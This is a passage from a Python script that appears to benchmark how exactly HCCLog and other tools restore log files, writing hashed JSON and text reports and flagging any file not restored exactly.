                if (g in ('all', info['group']) or (g.startswith('all but') and info['group'] != 'control'
                                                    and not (g.endswith('post hoc') and info['post_hoc']))):
                    n['files'] = n.get('files', 0) + 1
                    what = outcomes[info['id'], col]['outcome']
                    n[what] = n.get(what, 0) + 1
            if n:
                per[g] = dict(sorted(n.items()))
    with open(a.base, 'rb') as f:
        base_file_sha = hashlib.sha256(f.read()).hexdigest()
    result = {
        'meta': dict(logtools.machine(), script=os.path.basename(__file__), date=time.strftime('%Y-%m-%d'),
                     base=os.path.basename(a.base), base_size=os.path.getsize(a.base), base_sha256=base_file_sha,
                     base_lines_used=BASE_LINES, base_lines_sha256=base_sha, timeout_s=a.timeout,
                     corpus_sha256=hashlib.sha256(''.join(i['sha256'] for i, _ in made).encode()).hexdigest(),
                     tool_versions={t[1]: found[t[1]] for t in wanted}),
        'tools': [{'column': c, 'job': '%s=%s' % (t, p), 'what': w} for c, t, p, w in wanted],
        'cases': [i for i, _ in chosen],
        'outcomes': [outcomes[i['id'], c] for i, _ in chosen for c in cols],
        'summary': summary,
    }
    os.makedirs(a.out, exist_ok=True)
    stem = os.path.join(a.out, 'fidelity-partial' if partial else 'fidelity')
    with open(stem + '.json', 'w') as f:
        json.dump(result, f, indent=1, sort_keys=True)
        f.write('\n')
    width = max(len(c) for c in cols) + 1
    with open(stem + '.txt', 'w') as f:
        f.write('Fidelity test: %d files derived from the first %d lines of %s (SHA-256 %s)\n'
                % (len(chosen), BASE_LINES, os.path.basename(a.base), base_file_sha))
        for c, t, p, w in wanted:
            f.write('  %-14s %s [%s]\n' % (c, w, found[t]))
        f.write('\n%-20s %s\n' % ('file', ''.join(c.ljust(width) for c in cols)))
        group = None
        for info, _ in chosen:
            if info['group'] != group:
                group = info['group']
                f.write('-- %s\n' % group)
            f.write('%-20s %s\n' % (info['id'] + ('*' if info['post_hoc'] else ''),
                                    ''.join((outcomes[info['id'], c]['outcome'] if outcomes[info['id'], c]['outcome'] == 'exact'
                                             else outcomes[info['id'], c]['outcome'].upper()).ljust(width) for c in cols)))
        f.write('\n%-20s %s\n' % ('exact, of %d files' % len(chosen),
                                  ''.join(str(summary[c]['all'].get('exact', 0)).ljust(width) for c in cols)))
        f.write('* added after the source of the tools under test had been read (post hoc)\n\nThe files\n')
        for info, _ in chosen:
            f.write('  %-20s %9d B %5d lines  %s\n' % (info['id'], info['size'], info['lines'], info['what']))
        f.write('\nEvery cell that is not "exact"\n')
        for info, _ in chosen:
            for c in cols:
                o = outcomes[info['id'], c]
                if o['outcome'] != 'exact':
                    f.write('  %-20s %-14s %s: %s\n' % (info['id'], c, o['outcome'], one_line(o)))
    print('wrote %s.json and %s.txt' % (stem, stem))
    ours = [(cid, col, o['outcome']) for (cid, col), o in outcomes.items() if col in OURS and o['outcome'] != 'exact']
    if ours:
        print('\n*** HCCLog DID NOT RESTORE EVERY FILE EXACTLY: this is a defect of HCCLog ***')
        for cid, col, what in ours:
            print('*** %s on %s: %s' % (col, cid, what))
        return 2
    return 0


if __name__ == '__main__':
    sys.exit(main())
